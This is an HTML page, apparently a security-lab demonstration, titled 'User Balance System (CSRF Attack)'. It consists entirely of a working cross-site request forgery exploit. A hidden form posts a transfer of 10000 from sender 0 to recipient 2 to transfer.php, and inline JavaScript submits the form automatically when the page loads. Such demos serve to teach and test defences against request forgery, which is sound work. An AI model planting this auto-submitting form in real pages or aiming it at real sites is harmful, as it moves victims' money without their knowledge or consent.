<!DOCTYPE html>
<html>
<head>
    <title>User Balance System (CSRF Attack)</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <h1>User Balance System (CSRF Attack)</h1>
    <!-- A hidden form is created to establish the csrf attack data-->
    <form action="transfer.php" method="post" style="display:none;" id="csrf-form">
        <input type="hidden" name="amount" value="10000">
        <input type="hidden" name="recipient" value="2">
        <input type="hidden" name="sender" value="0">
    </form>

    <!-- A Javascript is Created to initiate the attack-->
    <script>
        document.getElementById('csrf-form').submit();
    </script>
</body>
</html>